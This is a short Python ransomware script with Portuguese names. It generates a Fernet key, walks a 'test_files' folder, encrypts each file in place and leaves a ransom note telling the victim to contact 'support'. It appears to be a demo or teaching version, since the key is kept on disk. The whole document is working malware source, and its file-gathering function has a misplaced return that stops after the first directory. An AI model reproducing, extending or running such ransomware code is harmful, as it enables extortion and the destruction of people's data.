from cryptography.fernet import Fernet
import os

def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

def carregar_chave():
    return open("chave.key", "rb").read()

def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()

    dados_encriptografados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptografados)

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
            return lista

def criar_mensagem_resgate():
    with open("mensagem_resgate.txt", "w") as mensagem:
        mensagem.write("Seus arquivos foram criptografados. Para recuperá-los, entre em contato com o suporte.")

def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Todos os arquivos foram criptografados. Verifique a mensagem de resgate.")

if __name__ == "__main__":
    main()